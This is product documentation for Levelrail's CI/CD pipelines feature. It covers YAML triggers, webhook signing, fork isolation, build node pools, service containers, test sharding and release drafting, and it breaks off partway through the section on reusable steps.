---
title: "Pipelines"
description: Define CI/CD pipelines as YAML with triggers, jobs, matrix builds, approvals, and deploys, and run them on your own nodes.
"og:url": "https://docs.levelrail.com/pipelines"
---

Run tests, build, wait for approval and deploy from a YAML file in your repository. Save a file as `.pipelines/release.yaml` (see [A first pipeline](#a-first-pipeline)), then:

```bash
levelrail-cli pipelines validate .pipelines/release.yaml
levelrail-cli pipelines save my-app .pipelines/release.yaml
```

In the dashboard, open **Pipelines** in the app's sidebar.

A pipeline is a YAML file that describes what should happen when code changes: run tests in a container, build an image, wait for a person to approve, then deploy. Pipelines sit on top of the build and deploy features that already exist. They call those primitives; they never touch the reconciler, and no AI is involved in running one.

Each pipeline belongs to one app. Open **Pipelines** in an app's sidebar, use the CLI (`levelrail-cli pipelines ...`), or the API under `/api/v1/apps/{name}/pipelines`.

```mermaid
flowchart LR
  P["Push to main"] --> T["test stage<br/>go test ./..."]
  T -->|success| B["build stage<br/>builds image, records output"]
  B --> A{"approval gate<br/>(deploy ability)"}
  A -->|approved| D["deploy stage<br/>blue-green, waits for ready"]
  A -->|rejected| Cancel["run cancelled"]
  D --> N["notify<br/>deploy notification targets"]
```

## A first pipeline

```yaml
version: 1
name: release
on:
  push:
    branches: [main]
  manual: {}
stages: [test, build, deploy]
jobs:
  test:
    stage: test
    image: golang:1.23
    steps:
      - run: go test ./...
  build:
    stage: build
    steps:
      - uses: build
        id: image
  ship:
    stage: deploy
    steps:
      - uses: approval
        with:
          message: Deploy to production?
          approvers: deploy
      - uses: deploy
        with:
          strategy: blue-green
      - uses: notify
        with:
          message: release shipped
```

What happens on a push to `main`:

1. `test` runs `go test ./...` in a `golang:1.23` container with your repository checked out at `/workspace`.
2. `build` starts once `test` succeeded (stages run in order). It builds the app's image from the same commit and records it as the job output `image`.
3. `ship` pauses at the approval gate. Anyone holding the `deploy` ability can approve or reject it from the run page, the CLI, or the API.
4. After approval, `deploy` points the app at the image `build` produced and waits until the app reports ready. `notify` then sends the message to the app's deploy notification targets.

## Where to find it

<img src="/assets/screenshots/pipelines-light.png" alt="Levelrail Pipelines page before any run exists, showing a sample pipeline file and the Create a pipeline button" className="block dark:hidden" />
<img src="/assets/screenshots/pipelines.png" alt="Levelrail Pipelines page before any run exists, showing a sample pipeline file and the Create a pipeline button" className="hidden dark:block" />

Open **Pipelines** in the main sidebar (or press the [command palette](/command-palette) and type "Pipelines") to see recent runs across every app you can read. The screenshot shows the first-run view, before any pipeline has run. The page shows how many runs are active, how many failed in the last 24 hours, how many wait for approval, and the 24 hour success rate. A "Needs attention" strip lists failed runs and runs waiting on an approval or a fork hold, with **Approve** and **Reject** buttons when you hold the required ability. The table below filters by status, app, pipeline name, and trigger, loads more on demand, and refreshes on its own while a run is active. Click a row to open the run. With no runs yet, the page shows a sample pipeline and a **Create a pipeline** button that asks for an app and opens its Pipelines tab.

The same view is available from the CLI and API:

```
levelrail-cli pipelines runs --all --status failed --app web --limit 20
levelrail-cli pipelines runs --all --json
```

`GET /api/v1/pipeline-runs` takes `status` (`running`, `failed`, `succeeded`, `cancelled`, `waiting_approval`, `held`), `app`, `pipeline`, `trigger`, `limit`, and a `cursor` from the previous page's `next_cursor`. `GET /api/v1/pipelines/summary` returns the counts. Both only include apps the caller may read.

## Where pipeline files live

You can edit a pipeline in the dashboard, or keep it in your repository. A repository copy is synced automatically (see [Repository sync](#repository-sync)) and can also be loaded by hand with the CLI:

```
levelrail-cli pipelines validate .pipelines/release.yaml
levelrail-cli pipelines save my-app .pipelines/release.yaml
levelrail-cli pipelines save my-app .            # every file in the repo's pipeline directory
```

A repository's pipeline directory is found by trying `.pipelines/`, then `.ci/pipelines/`, then a directory named after the platform's brand (the CLI asks the control plane for it). `validate` runs locally with no API call, so it works in CI and pre-commit hooks. `save` copies the file into the control plane.

The JSON Schema behind validation is served at `GET /api/v1/pipelines/schema`, and the dashboard editor shows problems by line.

## Run a job on your machine

`run-local` runs a pipeline file's jobs in your local Docker daemon, so you can reproduce a CI failure without pushing. It makes no API call.

```
levelrail-cli pipelines run-local .pipelines/ci.yaml                 # every job
levelrail-cli pipelines run-local .pipelines/ci.yaml test            # test and everything it needs
levelrail-cli pipelines run-local .pipelines/ci.yaml test --env-file ~/ci.env --secret NPM_TOKEN --param version=1.2.3
```

The file is validated like on the server, and the server's engine drives the run: `needs` and stage order, `matrix`, `parallel`, `if`, retries, timeouts, `continue_on_error`, `finally`, service containers and artifacts behave the same.

| Topic | Local behavior |
| --- | --- |
| Source | Each job gets a fresh copy of `--dir` (default: the current directory) in `/workspace`. Uncommitted changes are included. Your files are never changed. |
| Left out of the copy | `.env` and `.env.*` files (unless `--include-env-files`), the `--env-file`, and anything matching `--exclude`. Git ignore rules are not applied, and `.git` is copied, including any credentials stored in its config. |
| Size | The copy is capped by `APP_RUN_LOCAL_MAX_WORKSPACE_BYTES` (default 2 GiB). |
| Secrets | Read only from `--env-file` or `--secret NAME[=VALUE]` (`NAME` alone reads your shell). Never fetched from a server. A referenced secret that is missing, or shorter than 3 characters, fails the command. Values are replaced with `***` in output. |
| Variables | `CI=true`, `PIPELINE_LOCAL=true`, `PIPELINE_JOB`, `PIPELINE_APP` (`--app`), `PIPELINE_TRIGGER=manual`. `PIPELINE_REF` and `PIPELINE_SHA` are empty unless you pass `--ref` and `--sha`. |
| Containers | No privileged mode, no host network, no Docker socket and no host directory mounts. Jobs can reach the internet over Docker's default bridge network. |
| Cleanup | Containers, networks and volumes are removed when the run ends, fails or is interrupted. The first Ctrl-C cancels and still runs `finally` steps, a second one stops those too. Containers and volumes carry the `run-local.session` label or a `runlocal-` name, so you can find leftovers after a forced kill. Pulled images are kept. |

Not supported locally: the `build`, `deploy`, `promote`, `rollback`, `notify`, `approval`, `backup`, `run-job` and `release` steps, `node`, `runs_on`, `oidc`, job `cache`, step `cache`, test `reports` and extra `test` step options. If a selected job or one it needs uses any of these, the command lists them and runs nothing. `on` triggers and `concurrency` do not apply to a local run.

The command exits 0 when the run succeeds, 5 when it fails or is cancelled, and 2 when the file or the selected jobs cannot be run. `--json` prints the final report to stdout and job output to stderr.

## Repository sync

When the app has a git repository connected, its pipeline directory is the source for its pipeline definitions. On every push to the app's tracked branch the control plane reads the directory at that commit (a shallow, in-memory clone with the app's deploy token) and saves each `*.yaml` and `*.yml` file. A pipeline is named by its `name:` field, or by the file name without its extension. The push's own pipelines start after the sync finishes, so a run uses the pipeline files of the commit that triggered it. A push to any other branch, and a tag push, does not sync.

```
levelrail-cli pipelines sync my-app
levelrail-cli pipelines sync my-app --repo-truth=true
```

The Pipelines page shows a **synced from `<sha>`** badge, a **Sync now** button, and a per-app **Repository is source of truth** switch. Each pipeline synced from the repository carries a `repo <sha>` badge.

Editing a synced pipeline in the dashboard is allowed, and it is never lost silently:

| Situation | Result |
| --- | --- |
| The definition was not edited since the last sync | The sync updates it to the repository's version |
| It was edited (or was created in the dashboard with the same name) and the repository differs | It is kept, marked **edited since sync**, and reported as `diverged` |
| The switch **Repository is source of truth** is on | The repository's version overwrites the edit |

A file that fails validation, is larger than 256 KiB, repeats another file's name, or has deploy, promote, rollback, or notify steps that act on a different app is reported as `invalid` or `refused` and not saved: steps that act on other apps can only be saved through the API by a caller with the `root` ability, and a push must not be able to grant that. At most 64 files are read. A definition whose file is deleted from the repository is left in place; delete it in the dashboard.

## Triggers

```yaml
on:
  push:
    branches: [main, "release/*"]
  pull_request:
    branches: [main]
  tag:
    patterns: ["v*"]
  schedule: ["0 3 * * *"]
  manual: {}
  api: true
  webhook: {}
```

| Trigger | Starts a run when |
| --- | --- |
| `push` | a push reaches a matching branch (through the app's git webhook) |
| `pull_request` | a pull request is opened or updated against a matching branch |
| `tag` | a tag matching a pattern is pushed |
| `merge_group` | GitHub's merge queue asks for checks on a queued group |
| `schedule` | a five-field cron expression comes due (missed runs are not replayed) |
| `manual` | someone starts it from the dashboard or a CLI login session, with the declared parameters. API tokens and CI need `api: true` |
| `api` | an API token starts it |
| `webhook` | another system POSTs to the pipeline's secret webhook URL |
| `pipeline` | another pipeline of the same owner finishes (see [Start after another pipeline](/pipelines-chaining#start-after-another-pipeline)) |
| `alert` | a named alert rule starts firing (see [Start when an alert fires](/pipelines-chaining#start-when-an-alert-fires)) |
| `cert_renewed` | a host gets a new certificate, optionally limited by `hosts` globs (see [Do something when a certificate renews](/domain-certificates#do-something-when-a-certificate-renews)) |

A trigger key with no value (`push:`) means "on, any branch". A file with no `on` block is manual and API only. Branch and tag filters accept `*` (within one path segment) and `**`. A `pull_request` trigger's `branches` filter matches the pull request's target branch.

### Parameters

A pipeline declares the values a run may set. Manual runs, API calls, and webhooks all use the same list, and the server validates every value before a run is queued.

```yaml
parameters:
  - { name: environment, type: choice, choices: [staging, production], default: staging }
  - { name: skip_tests, type: boolean, default: false }
  - { name: release_note, required: true, description: Shown in the deploy notification }
```

| Field | Meaning |
| --- | --- |
| `name` | Letters, digits, and underscores, starting with a letter |
| `type` | `string` (the default), `choice` (value must be one of `choices`), or `boolean` (`true` or `false`) |
| `default` | Used when the run does not set the value |
| `required` | The run is rejected when the value is empty |
| `description` | Shown under the field in the **Run with parameters** dialog |

The older `on.manual.inputs` map still works and accepts the same fields (`options` is the older spelling of `choices`). A value that is not declared, not one of the choices, not `true` or `false` for a boolean, or longer than `APP_PIPELINE_INPUT_MAX_BYTES` (4096) is rejected with a 400 and nothing is queued.

Parameters are recorded on the run and shown on the run page. Scripts read them as <span v-pre>`${{ inputs.name }}`</span> (passed as data, like every attacker-influenced value) or as the environment variable `PIPELINE_INPUT_<NAME>`.

```
levelrail-cli pipelines run my-app ship --param environment=production --param skip_tests=true
```

### Webhook triggers

`webhook: {}` under `on` lets another system start the pipeline by POSTing to a secret URL. Turn the trigger on from the **Webhook** button on the pipeline row, or with the CLI:

```
levelrail-cli pipelines triggers my-app ship --enable --hmac
levelrail-cli pipelines triggers my-app ship --deliveries
levelrail-cli pipelines triggers my-app ship --replay <delivery-id>
levelrail-cli pipelines triggers my-app ship --rotate
```

The URL is `POST /api/v1/hooks/pipeline/{pipeline-id}/{token}`. It needs no session: the token is the credential. It is shown once when created or rotated and only its sha256 is stored, so a lost token is replaced with **Rotate**, which invalidates the old URL at once. A wrong token, an unknown pipeline, and a disabled trigger all answer the same 404.

- **Signatures.** With `--hmac` the caller must also send `X-Hub-Signature-256: sha256=<hex>`, the HMAC SHA-256 of the raw body under the signing secret (shown once, held in the encrypted secrets store). This is the same scheme GitHub uses, so GitHub webhooks can point at the URL directly. Gitea and Forgejo's `X-Gitea-Signature` (bare hex) and GitLab's `X-Gitlab-Token` (the signing secret as the token) are accepted too. The signature covers only the body, so query parameters on a push to an HMAC pipeline are ignored.
- **Push events.** A GitHub, GitLab, Gitea, or Forgejo push webhook is recognised by its event header. The pushed `ref` and commit set the run's ref and sha. Pings, other event types, and branch or tag deletions answer `200` with `"status": "ignored"` and start nothing.
- **Branch and tag filters.** `webhook: { branches: [main, "release/*"], tags: ["v*"] }` limits which pushes run. With neither set every delivery runs. Once either is set, a push whose kind has no matching list is answered `200` with `"status": "skipped"`. Skipped and ignored deliveries show in the history with the reason. Scheduled runs (`on.schedule`) and tag pushes through the app's git webhook (`on.tag`) are separate triggers and are not affected.
- **Body.** The body must be `application/json` (valid JSON), `application/x-www-form-urlencoded`, or `text/plain`, and at most `APP_PIPELINE_WEBHOOK_MAX_BODY` bytes (65536). It is stored on the run and exposed to jobs as `PIPELINE_WEBHOOK_PAYLOAD` and `PIPELINE_WEBHOOK_CONTENT_TYPE`. It is data only: it is never interpolated into a script or executed.
- **Parameters.** Query-string values set declared parameters (`?environment=production`). `ref` and `sha` set the run's ref and commit.
- **Signed pushes.** With `--hmac`, a push body is trusted and nothing else: query values (`ref`, `sha`, parameters) are ignored, and a body already delivered (within the kept history) answers `"status": "duplicate"`.
- **Retries.** Send an `Idempotency-Key` header (GitHub's `X-GitHub-Delivery` also works). A repeated key returns the first run with `"status": "duplicate"` and starts nothing.
- **Limits.** Requests are rate limited per client and pipeline (`APP_WEBHOOK_RATE_LIMIT_RPM`).
- **History.** Every authenticated delivery is kept (`APP_PIPELINE_WEBHOOK_DELIVERIES_KEEP`, 100 per pipeline) with its outcome and reason. **Replay** starts a new run from an accepted delivery's stored body and query. Deliveries rejected for a bad signature, content type, or size cannot be replayed.

### Path filters

`push` and `pull_request` triggers can limit runs by the files a change touched:

```yaml
on:
  push:
    branches: [main]
    paths: ["src/**", "go.mod"]
    paths_ignore: ["**/*_test.go"]
  pull_request:
    types: [opened, synchronize]
    paths_ignore: ["docs/**", "**/*.md"]
```

A run starts when at least one changed file matches `paths` (or `paths` is empty) and is not matched by `paths_ignore`. A change that fails the filter starts no run and is recorded in **Recent triggers** as `skipped: no changed path matched paths` or `skipped: every changed path matched paths_ignore`. Globs support `*` and `?` within one path segment, `**` as a whole segment, `[abc]` classes, and `{a,b}` alternatives. Dotfiles match like any other file, and Windows separators are treated as `/`.

The changed files come from the webhook payload when it lists them (GitHub, GitLab, and Gitea push events do, up to 20 commits). Otherwise the control plane asks the git provider (compare, pull request files, or diffstat on Bitbucket) using the connected provider credentials. If the file list cannot be read (no credentials, a rate limit, a new branch with no base commit), the run starts anyway. A filter never blocks a run because of a lookup failure.

`types` on `pull_request` limits which actions start a run: `opened` (a new pull request), `reopened`, and `synchronize` (new commits). Empty means all three. Bitbucket does not report reopens separately. `merge_group` takes `branches` only, no path filters. A change list longer than the provider's paging limit is treated as unknown and the run starts.

### Merge queues

```yaml
on:
  merge_group:
    branches: [main]
```

GitHub's merge queue sends a `merge_group` webhook when it wants checks on a queued group. A `merge_group` trigger starts a run on the group's head commit, so the required status appears on the queue's temporary branch. Subscribe the repository webhook to the "Merge groups" event. `branches` matches the branch the group merges into.

### Reporting status to the git provider

A run posts its state to the provider that hosts the app's repository as a commit status named after the brand short name and the pipeline (`<short name>/pipeline/<name>`): `pending` when it starts, then `success`, `failure`, or `error` (cancelled). The status links to the run page when a dashboard URL is set under Settings. Providers: GitHub commit statuses, GitLab commit statuses, Gitea statuses, and Bitbucket build statuses.

Reporting is on by default when the app has a connected git source and provider credentials, and a run started by a webhook posts it like any other run. Turn it off for every run with the live setting `pipelines.post_commit_status` (Settings, Deploys), per pipeline with `report_status: false`, per app with `levelrail-cli apps git-source settings my-app --report-status=false` (or the app's Source page), or for the whole server with `APP_GIT_STATUS_ENABLED=false`. A failed post (a rate limit, a revoked token) never fails or delays the run: the run records a warning, the run page shows it next to the commit, `levelrail-cli pipelines runs` shows it in the REPORTED column, and the runs list shows it in the **Forge status** column. The post uses the credentials of the connected provider and never logs them. Runs list the last status they posted as a link to the commit.

```yaml
report_status: true
```

`levelrail-cli pipelines save my-app ci.yaml --paths "src/**" --paths-ignore "**/*.md" --report-status=false` applies the same fields to the file before saving. The pipeline editor has the fields too.

### Pull requests from forks

A pull request from another repository carries code you have not reviewed, and a pipeline can read the app's secrets. Each `pull_request` trigger therefore sets a fork policy:

```yaml
on:
  pull_request:
    branches: [main]
    forks: approve
```

| `forks` | What happens to a pull request from a fork |
| --- | --- |
| `block` (default) | No run is created. The decision is recorded in the trigger log. |
| `approve` | A run is created held for approval. No job starts, no container is created, and no secret is read until someone with the `deploy` ability approves it on the run page or with `levelrail-cli pipelines approve`. A rejected run is cancelled. |
| `allow` | The run starts without an approval. |

A run of a fork pull request, approved or allowed, and any rerun of it, is isolated:

- It gets no pipeline secrets and no OIDC tokens. A step that references a secret fails.
- Only `run`, `test`, artifact, approval and notify steps work. Build, deploy, promote, rollback, backup, run-job and release steps fail.
- Job `cache:` entries are not mounted, so every run starts cold.
- The job container drops all capabilities beyond the instance defaults, sets no-new-privileges and a process limit (`pipelines.restricted_pids_limit`).
- It does not run on the control plane host. Add a build node, name one with the job's `node`, or turn on the `pipelines.fork_runs_on_control_plane` setting. Once an untrusted node pool exists (see [Node labels and pools](#node-labels-and-pools)), that setting no longer applies.

Pull requests from the same repository keep the pipeline's secrets, but use their own job cache volumes. Set `secrets: none` on the `pull_request` trigger to run them without secrets, OIDC tokens or the build and deploy steps.

Pull request runs recorded before this behaviour existed are treated as fork runs if they are queued, still running or rerun.

A pull request whose head repository cannot be determined from the webhook payload (for example a deleted fork) is treated as a fork. Held runs never delay other runs in the same concurrency group. GitHub, GitLab, Gitea, and Bitbucket are all checked.

### Why a push did not start a run

The Pipelines page lists **Recent triggers**: for each recent push, tag, or pull request, whether a run started, was held, or was skipped, and why (a branch filter that did not match, a fork blocked by policy, an invalid definition, or no pipeline listening for that event). `levelrail-cli pipelines triggers my-app` prints the same list, and the API serves it at `GET /api/v1/apps/{name}/pipeline-triggers`. The newest 200 decisions per app are kept.

## Jobs and steps

### Node labels and pools

`runs_on` lists node labels a job requires, as `key` (any value) or `key=value`. Set labels with `levelrail-cli nodes labels <node> key=value ...` (this replaces the node's labels). A job that names `node` ignores `runs_on`.

```yaml
jobs:
  test:
    image: golang:1.25
    runs_on: [gpu, arch=arm64]
    steps:
      - run: go test ./...
```

A job with `runs_on` never runs on the control plane. If no build node carries the labels, the job fails and names them. If matching nodes exist but none can take it now (offline, cordoned, low disk), it stays queued with that reason until one can, or until you cancel the run. The job's reason shows its queue position. When several projects wait for the same nodes they take turns, so one busy project does not hold the line. Add labels with `levelrail-cli nodes label <id> arm64 gpu team=ci` (a bare `amd64` or `arm64` sets `arch`).

`levelrail-cli nodes build-pool <node> trusted|untrusted|none` sets the `pool` label. Nothing changes until at least one node is `untrusted`. From then on:

- Runs without secrets (fork pull requests, `secrets: none`) run only on untrusted pool nodes, never on the control plane.
- Other runs, including same repository pull requests that keep secrets, and app builds are never routed to untrusted pool nodes.
- A job whose `node` is in the wrong pool fails.

Which pool a run needs comes from its trigger and isolation, not from `node` or `runs_on`.

### Containers and steps

A job runs in one container, on one node, with a workspace volume mounted at `/workspace`. Steps run in order inside that container.

```yaml
jobs:
  test:
    image: node:22
    node: build-1             # optional, default is the local node
    env: { CI: "true" }
    resources: { memory: 2Gi, cpu: 2 }
    timeout: 20m
    retries: 1                # re-run the whole job once if it fails
    cache:
      - { key: npm, path: /root/.npm }
    steps:
      - run: npm ci
      - run: npm test
        env: { NODE_ENV: test }
        timeout: 10m
        retries: 2
        continue_on_error: true
```

Steps that run in the container: `run` (a shell script), `test` (`with.command`), `artifact-upload`, and `artifact-download`. Steps that act through the control plane, with no container: `build`, `deploy`, `promote`, `rollback`, `notify`, `approval`, `backup`, `run-job`, and `release`. A job made only of those steps starts no container and needs no `image`.

| Step | `with` keys | Effect |
| --- | --- | --- |
| `build` | `type` (`dockerfile` or `railpack`), `context`, `dockerfile`, `image`, `tag`, `files` | Builds an image from the run's commit with the same builder deploys use. Sets the output `image`. It does not deploy. `files` adds files from earlier steps, see [Build with files from earlier steps](#build-with-files-from-earlier-steps). |
| `deploy` | `service`, `image`, `strategy`, `wait` | Points a service at an image and waits for it to become ready. `image` defaults to the `image` output of a needed job. `strategy` is `rolling`, `recreate`, or `blue-green`. |
| `promote` | `from`, `to` | Deploys the image currently running in `from` to `to`. |
| `rollback` | `service` | Redeploys the previous known-good image. |
| `notify` | `message`, `app` or `channel`, `on` (`always`, `success`, `failure`) | Sends a message to the app's deploy notification targets, or to one notification channel in project and instance pipelines. |
| `approval` | `message`, `approvers` (`deploy`, `write`, `root`), `timeout` | Pauses the job until someone with that ability decides. |
| `backup` | `database`, `target`, `label` | Backs up a managed database to a backup target (by ID) and waits for it. Sets the output `backup_id`. |
| `run-job` | `command`, `app` | Runs `command` with `sh -c` as a one-off job on `app` (default: the pipeline's app) and waits for it to succeed. Needs exec access enabled on the app. Output stays in the app's job run history. |
| `release` | `tag`, `name`, `notes`, `draft`, `prerelease` | Drafts a GitHub release on the app's connected repository for a person to publish, see [Draft a GitHub release](#draft-a-github-release). Sets the outputs `release_tag` and `release_url`. |
| `artifact-upload` | `name`, `path` | Copies files from the workspace into a run-wide artifact. |
| `artifact-download` | `name`, `path` | Copies an artifact into the workspace. |

### Draft a GitHub release

`release` creates a draft GitHub release for the commit the run is on. It never publishes one and never creates a tag: a person reviews the draft on GitHub and publishes it there. On a run started by a tag it needs no arguments:

```yaml
on:
  tag:
    patterns: ["v*"]
jobs:
  publish:
    steps:
      - uses: release
```

On any other run, name the tag. When it does not exist, GitHub creates it on the run's commit once the draft is published:

```yaml
      - uses: release
        with:
          tag: v${{ inputs.version }}
          prerelease: "true"
```

- Notes list the commits since the latest release, grouped into breaking changes, features, fixes and other changes by their `feat:` and `fix:` prefixes. Merge commits are left out. Set `notes` to write your own.
- A tag that already points at another commit fails the step. A tag that already has a published release is left as it is. Until the draft is published, each run makes a new draft, so delete the ones you do not need.
- Asking to publish is refused: `draft` can only be `"true"`, which is also the default, and there is no `publish` key. `release_url` links to the draft, which only people who can write to the repository can open.
- The step only writes to the repository connected to the pipeline's app, through the connected GitHub App. The App needs the `Contents: read and write` permission. Without it the step fails and says so.
- The repository must have been connected by an instance administrator or a member of the default team. A pipeline with this step can be saved and started only by them too, not by someone who belongs only to other teams.
- Agent tokens cannot save, run, rerun, retry or replay a pipeline with this step. A person has to.
- A pipeline without this step can start one that has it through `on.pipeline`. Whoever started the first run, the result is still only a draft.
- Secret values are masked in the name and the notes, and mentions in commit subjects notify nobody.
- GitHub only. Repositories on other git hosts fail with a clear message.

### Notify a channel from a shared pipeline

Project and instance pipelines have no app, so `notify` takes `with.channel`, a channel name or ID. With `on: failure` or `on: always` and no `if`, the step also runs after an earlier step in the job has failed.

```yaml
      - run: ./nightly.sh
      - uses: notify
        with:
          channel: ops
          on: failure
          message: nightly job failed
```

An instance pipeline may use any channel. A project pipeline may use only channels of its own project, so not channels with no project or of another project. Channels with chat approvals or login notices are never available to it. This is checked each time the step runs. A channel that is missing or not allowed fails the step with the same message. An app pipeline that sets `with.channel` is rejected when saved. The message is cut at 1000 characters, group mentions are neutralised, and one run sends at most `pipelines.notify_max_per_run` messages (default 20).

Approval steps must come before any step that uses the container, because the container is not started while a job waits. `service`, `from`, `to`, and `app` must be literal names. Steps that target a different app than the pipeline's own can only be saved by a caller with the `root` ability.

Every step accepts `if`, `timeout`, `retries`, `continue_on_error`, `env`, and `secrets`. A step after a failed one is skipped unless its `if` says otherwise (`if: failure()` or `if: always()`).

`backup`, `run-job` and `release` are privileged. The `with` values of `backup` and `run-job` must be literals. Saving, manually starting, rerunning, retrying, or replaying a pipeline with them needs `root` on every `run-job` app, and `write_sensitive` on every backed up database and on an app that publishes releases. Repository sync refuses such files, and the steps fail on pull request and held runs. If a `backup` step times out or is cancelled, the backup itself keeps running.

Schedule, push, tag, merge group, and webhook runs have no caller, so the control plane records who last saved the pipeline and what its app and database names pointed to. At run start the run fails if that user or token is gone or lost the ability, or if a name now belongs to a different app or database. Pipelines saved before this was recorded fail the same way until saved again. A plain rerun is authorized against, and runs, the current definition.

### Build with files from earlier steps

`build` starts from a fresh clone of the run's commit. To use what an earlier step produced, such as a compiled bundle, name it in `with.files`:

```yaml
jobs:
  image:
    image: node:22
    steps:
      - run: npm ci && npm run build
      - uses: build
        with:
          files: dist, public/version.json
```

The paths are relative to the workspace, one per line or separated by commas. They are copied over the clone before the build and replace files with the same name. Other files in the same directory stay. Files that a needed job stored as `artifacts` are in the workspace too, so they can be named here.

- The job needs an `image`, because the files are read from its container.
- `.dockerignore` still applies. If it lists `dist`, the Dockerfile cannot copy it.
- Paths are literal: no globs, expressions, absolute paths, `..` or `.git`.
- The artifact limits for unpacked size and file count apply. A file that contains a secret value of the job fails the step, so the secret does not end up in the image.

### Service containers

`services` starts throwaway containers, such as a database, before a job's container steps. The job reaches each one by its `name` as the host name.

```yaml
jobs:
  test:
    image: golang:1.25
    env:
      DATABASE_URL: postgres://postgres:test@postgres:5432/postgres?sslmode=disable
      REDIS_ADDR: redis:6379
    services:
      - name: postgres
        image: postgres:17-alpine
        env: { POSTGRES_PASSWORD: test }
        health:
          command: pg_isready -h 127.0.0.1 -U postgres
      - name: redis
        image: redis:7-alpine
        command: [redis-server, --save, ""]
        health:
          command: redis-cli ping
          interval: 2s
          timeout: 30s
    steps:
      - run: go test ./...
```

| Field | Meaning |
| --- | --- |
| `name` | Host name inside the job: lowercase letters, digits and hyphens, unique in the job. |
| `image` | Image to run. Expressions are not allowed here. |
| `env` | Environment variables. Expressions, including `secrets.*`, are allowed. |
| `command` | Optional list of arguments that replaces the image's default command. |
| `health.command` | Shell command run inside the service (the image needs `sh`) until it exits 0. Without it, the service only has to stay running, or pass the image's own health check. |
| `health.interval`, `health.timeout` | Time between checks (default and minimum 1s), and a shorter wait than the setting. |

Services start in the listed order, and each must be healthy before the next. A service that exits or is not healthy within `pipelines.service_health_timeout` (default 2m) fails the job with its name and the end of its log. Each job, including each matrix instance, gets its own private network. The containers, their anonymous volumes and the network are removed when the job ends, fails, is cancelled or times out. Leftovers from a control plane crash are removed after the restart, and leftovers on a server that lost its connection are removed soon after it reconnects.

Services run on the same server as their job. A job with services is placed like any other: name a server with `node`, ask for labels with `runs_on`, or leave both out and the [build placement](#where-jobs-run) decides. To keep test databases away from your apps, send the job to a build server:

```yaml
jobs:
  test:
    image: golang:1.25
    runs_on: [ci]
    services:
      - name: postgres
        image: postgres:17-alpine
        env: { POSTGRES_PASSWORD: test }
        health: { command: pg_isready -h 127.0.0.1 -U postgres }
    steps:
      - run: go test ./...
```

In the visual editor, open a job and pick a server or labels under **Runs on**. The CLI does the same without touching your comments:

```bash
levelrail-cli pipelines edit --file ci.yaml --op '{"op":"set_placement","job":"test","runs_on":["ci"]}'
levelrail-cli pipelines edit --file ci.yaml --op '{"op":"set_placement","job":"test","node":"<node-id>"}'
```

An op with neither `node` nor `runs_on` goes back to automatic placement.

Limits:

- Another server needs a recent agent. Placement skips a server whose agent is too old and names it in the reason; a job that names such a server fails before anything starts.
- Untrusted runs (fork pull requests, `secrets: none`) cannot use services.
- A job with services that is placed on the control plane waits while the control plane has no free job slot.
- A job may declare `pipelines.service_max_per_job` services (default 5). Each gets `pipelines.service_memory_mib` (1024), `pipelines.service_cpu_millis` (1000) and `pipelines.service_pids_limit` (1024). The job's `resources` replaces the memory and CPU defaults for each service, up to `pipelines.service_max_memory_mib` (4096) and `pipelines.service_max_cpu_millis` (4000).
- Services get no published ports, volumes, host paths, host network, extra privileges or Docker socket. They use the container hardening of the server they run on, with `NET_RAW` and `MKNOD` also dropped.
- The checkout and `build`, `deploy` and other control steps do not join the service network.

### Parallel shards

`parallel: N` runs a job as N copies that share everything but two variables: `CI_NODE_INDEX` (1 to N) and `CI_NODE_TOTAL` (N). Your script decides what each copy runs.

```yaml
jobs:
  test:
    image: python:3.12
    parallel: 4
    services:
      - name: db
        image: postgres:16
        env:
          POSTGRES_HOST_AUTH_METHOD: trust
    steps:
      - run: |
          find tests -name 'test_*.py' | sort |
            awk -v i="$CI_NODE_INDEX" -v n="$CI_NODE_TOTAL" 'NR % n == i - 1' > shard.txt
          pip install pytest && xargs pytest < shard.txt
```

- Each shard is its own job instance named `test[node_index=1,node_total=4]`, with its own container and services. It combines with `matrix`, and shards count against the same concurrency, node slot and resource limits as any other job.
- A job that `needs` a sharded job waits for every shard.
- `parallel` may be at most `pipelines.max_parallel` (default 16, up to 256), and times the matrix size at most 256. A run asking for more fails. With `parallel`, `node_index` and `node_total` cannot be matrix names.
- [Test history](#test-history-page) is recorded under the job without the shard, so a test keeps its history when it moves to another shard.

### Split tests by past timing

Add `test_split.list`, a command that prints one test file or test name per line, to give each shard its own part of the list, balanced by past durations from [test history](#test-history-page).

```yaml
jobs:
  test:
    image: python:3.12
    parallel: 4
    test_split:
      list: find tests -name 'test_*.py'
    reports:
      - type: junit
        path: results.xml
    steps:
      - run: pip install pytest
      - run: |
          . "$CI_SPLIT_ENV"
          [ "$CI_NODE_TEST_COUNT" -eq 0 ] || xargs pytest --junitxml=results.xml < "$CI_SPLIT_FILE"
```

- The list command runs once per shard, before the first `test` step or the first `run` step that mentions a `CI_SPLIT_` variable. Earlier steps can install tools.
- `CI_SPLIT_FILE` holds this shard's tests, one per line. `CI_SPLIT_ENV` is a shell file that sets `CI_NODE_TESTS` (space separated), `CI_NODE_TEST_COUNT` and `CI_SPLIT_MODE` (`timing` or `count`). A shard can get no tests, so check the count.
- Entries are matched to history by test name, class or suite. Entries without history count as a median one. With no history at all, the sorted list is split by count.
- Pull request, fork, restricted and held runs never supply timings.
- The first shard stores the plan for the run and the others follow it. Keep the list command deterministic: every listed test then runs in exactly one shard.

### Test history page

On a saved pipeline, **Test history** lists every recorded test, with views for flaky and newly failing tests. Search, job, ref, view and the opened test are kept in the URL, so a link shows the same list. The page says when only the newest results were read.

### Finally steps

A job's `finally` list runs after its `steps`, whether they succeeded, failed, timed out, or were cancelled. The block has its own limit, `finally_timeout`, separate from the job `timeout`. The runtime setting `pipelines.finally_timeout` (default 10m, seeded by `APP_PIPELINE_FINALLY_TIMEOUT`) is both the default and the maximum. A failed or cancelled job keeps that result and reason. A succeeded job with a failing `finally` step fails, unless the step sets `continue_on_error`. Cancelling stops the main steps and still runs `finally`; cancel again to stop the block too. After a control plane restart only the unfinished `finally` steps run, and the main result is kept.

```yaml
jobs:
  migrate:
    finally_timeout: 5m
    steps:
      - uses: backup
        with: { database: main-db, target: bkt_example }
      - uses: run-job
        with: { command: ./migrate.sh }
    finally:
      - uses: notify
        if: failure()
        with: { message: migration failed }
```

Finally steps without an `if` always run. `success()` and `failure()` refer to the main steps; after a cancel both are false. Container finally steps get `PIPELINE_JOB_STATUS` (`success`, `failure`, or `cancelled`). `approval` and step `cache` are not allowed there. The block does not run for a job that never started.

### Reusable steps

```yaml
templates:
  go-test:
    params: [pkg]
    steps:
      - run: go test ${{ inputs.pkg }}
jobs:
  test:
    image: golang:1.23
    steps:
